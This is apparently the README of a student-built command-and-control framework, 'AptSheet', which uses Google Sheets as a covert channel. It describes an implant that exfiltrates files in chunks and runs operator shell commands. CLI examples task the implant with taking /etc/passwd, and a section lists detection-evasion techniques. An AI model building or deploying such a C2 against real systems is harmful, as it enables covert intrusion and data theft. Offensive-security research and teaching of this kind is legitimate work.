# AptSheet — Educational C2 Framework via Google Sheets

> ⚠️ **Educational Purpose Only**: This is a research project for learning offensive security techniques in an authorized environment. Do not use for malicious purposes.

## 🚀 Quick Start

**Get running in 10 minutes:** See [docs/QUICKSTART.md](docs/QUICKSTART.md)

**Complete documentation:** See [docs/](docs/)

### 📚 Documentation

- **[Quick Start Guide](docs/QUICKSTART.md)** - Get up and running quickly
- **[Setup Guide](docs/SETUP.md)** - Detailed setup instructions
- **[Usage Guide](docs/USAGE.md)** - How to use the framework
- **[Architecture](docs/ARCHITECTURE.md)** - Technical architecture
- **[Builder Guide](docs/BUILDER_GUIDE.md)** - Building agents
- **[Stealth Guide](docs/STEALTH_GUIDE.md)** - Evasion techniques
- **[Troubleshooting](docs/TROUBLESHOOTING.md)** - Common issues

📖 **[Full Documentation Index](docs/README.md)**

## Overview

**AptSheet** is a fully functional Command & Control (C2) framework that uses Google Sheets as a covert communication channel. It demonstrates how legitimate cloud services can be abused for data exfiltration and remote command execution, mimicking APT (Advanced Persistent Threat) techniques.

### Architecture

```
┌────────────────────────────────────────────────────────────┐
│                    GOOGLE SHEETS LAYER                      │
│                                                             │
│  ┌───────────────────────────────────────────────────────┐ │
│  │           MASTER REGISTRATION SHEET                    │ │
│  │  (Agents auto-register here with unique IDs)          │ │
│  └───────────────────────────────────────────────────────┘ │
│                             │                               │
│                   ┌─────────┴─────────┐                    │
│                   ▼                   ▼                     │
│         ┌──────────────┐    ┌──────────────┐              │
│         │ Agent Sheet  │    │ Agent Sheet  │   ...        │
│         │ (Dedicated)  │    │ (Dedicated)  │              │
│         └──────────────┘    └──────────────┘              │
└────────────────────────────────────────────────────────────┘
           ▲                                  ▲
           │ Exfil + Tasks          Tasks +  │ Exfil
           │                                  │
  ┌────────┴────────┐              ┌─────────┴────────────┐
  │  AGENT (Implant)│              │  C2 SERVER (Operator)│
  │  agent/  │              │  server/          │
  └─────────────────┘              └──────────────────────┘
      Johannes                           Maria
```

## Project Structure

```
aptsheet/
├── common/                      # Shared infrastructure code (Matisse)
│   ├── config.py                # Centralized configuration
│   ├── utils.py                 # Shared utilities (jitter, encoding, etc.)
│   └── sheet_manager.py         # Google Sheets API wrapper
│
├── agent/                # Agent code (Johannes)
│   ├── agent.py                 # Main agent executable ⭐
│   ├── registration.py          # Auto-registration with master sheet
│   ├── exfiltration.py          # File chunking and upload
│   └── tasking.py               # Command polling and execution
│
├── server/                   # C2 server code (Maria)
│   ├── server.py                # C2 daemon (monitors agents) ⭐
│   ├── cli.py                   # Operator CLI interface ⭐
│   ├── agent_session.py         # Agent tracking
│   └── file_reconstructor.py   # Chunk reassembly
│
├── keys/                 # Service account keys (git-ignored)
│   ├── agent_service_account.json
│   └── c2_service_account.json
│
├── reconstructed/               # Retrieved files (git-ignored)
│
├── old_version/                 # Original prototype code (archived)
│
├── QUICKSTART.md                # 10-minute setup guide ⭐
├── SETUP.md                     # Complete installation guide
├── ARCHITECTURE.md              # Technical design details
└── requirements.txt             # Python dependencies
```

⭐ = Main executables

## Team Roles

| Role | Developer | Responsibility |
|------|-----------|---------------|
| **Agent ("Le Couteau")** | Johannes | Endpoint implant: data discovery, exfiltration, obfuscation, jitter |
| **C2 Server ("Le Chef")** | Maria | Server: monitoring sheets, file reconstruction, command interface |
| **Infrastructure ("L'Intendant")** | Matisse | GCP setup, service accounts, API quotas, integration |

## Features

### ✅ Fully Implemented

**Agent (Implant)**
- ✅ Auto-registration with master sheet
- ✅ Dedicated per-agent Google Sheets
- ✅ File exfiltration with chunking (5KB chunks)
- ✅ Base64 encoding for binary-safe transmission
- ✅ Jitter implementation (random 3-7s delays)
- ✅ Command polling and execution
- ✅ Heartbeat system (CPU, memory, network status)
- ✅ Multiple command types: download, shell, sysinfo, ls, pwd

**C2 Server**
- ✅ Master sheet monitoring (auto-discover agents)
- ✅ Multi-agent session management
- ✅ Automatic file reconstruction
- ✅ Task creation and tracking
- ✅ Operator CLI interface
- ✅ Real-time agent monitoring
- ✅ File integrity verification

**Infrastructure**
- ✅ Modular architecture with shared utilities
- ✅ Comprehensive error handling and retry logic
- ✅ Google Sheets API rate limiting
- ✅ Secure credential management
- ✅ Complete documentation

### 🔜 Future Enhancements
- [ ] Web UI dashboard (Flask/FastAPI)
- [ ] Code obfuscation layer
- [ ] Encrypted payloads (AES)
- [ ] Screenshot/keylog modules
- [ ] Process injection capabilities
- [ ] Lateral movement tools
- [ ] Agent self-update mechanism

## Quick Usage Examples

### Start C2 Server

```bash
python server/server.py
```

Monitors master sheet and automatically:
- Discovers new agents
- Reconstructs exfiltrated files
- Displays agent activity

### Run Agent (Target Machine)

```bash
# Persistent daemon mode
python agent/agent.py

# Single command mode (testing)
python agent/agent.py --once sysinfo
```

### Use Operator CLI

```bash
# List all agents
python server/cli.py list

# Show agent details
python server/cli.py show <agent_id>

# Task agent to download a file
python server/cli.py task <agent_id> download /etc/passwd

# Task agent to run shell command
python server/cli.py task <agent_id> shell "whoami"

# Retrieve exfiltrated files
python server/cli.py retrieve

# List reconstructed files
python server/cli.py files
```

## Installation

See [QUICKSTART.md](QUICKSTART.md) for 10-minute setup or [SETUP.md](SETUP.md) for complete instructions.

**Summary:**
```bash
# 1. Install dependencies
pip install -r requirements.txt

# 2. Setup Google Cloud (see SETUP.md)
#    - Create service accounts
#    - Download JSON keys to keys/
#    - Create master Google Sheet
#    - Share sheet with service accounts

# 3. Configure
#    Edit common/config.py with your master sheet ID

# 4. Run!
python server/server.py  # Terminal 1
python agent/agent.py  # Terminal 2
```

## Technical Details

### Data Flow

1. **Agent** reads target file → Base64 encode → Split into 5KB chunks
2. **Agent** writes chunks to Google Sheet with metadata:
   - `Timestamp`: When chunk was sent
   - `Session_ID`: Unique file identifier
   - `Chunk_Index`: Position in file (0-based)
   - `Total_Chunks`: How many chunks total
   - `Payload`: Base64 chunk data

3. **C2 Server** polls Google Sheet → Groups chunks by `Session_ID` → Checks completeness → Reconstructs file

### Detection Evasion Techniques

- **Jitter**: Random delays (3-7s) prevent fixed-interval patterns
- **Legitimate API usage**: Blends with normal Google Sheets traffic
- **Low rate**: Respects API quotas while avoiding burst detection

## Security Considerations

⚠️ **For research/education only in authorized environments**

- All credentials (`*.json`) are git-ignored
- Service accounts should have minimal required permissions
- Monitor GCP quotas to avoid suspension
- This demonstrates offensive techniques for defensive learning

## API Rate Limits

Google Sheets API quotas (free tier):
- **Read requests**: 100 per 100 seconds per user
- **Write requests**: 100 per 100 seconds per user

The agent's jitter implementation stays well below these limits.

## Contributing

This is a team project with defined roles:
- Infrastructure changes → Matisse
- Agent development → Johannes
- C2 server development → Maria

## License

Educational use only. Not for production or malicious deployment.
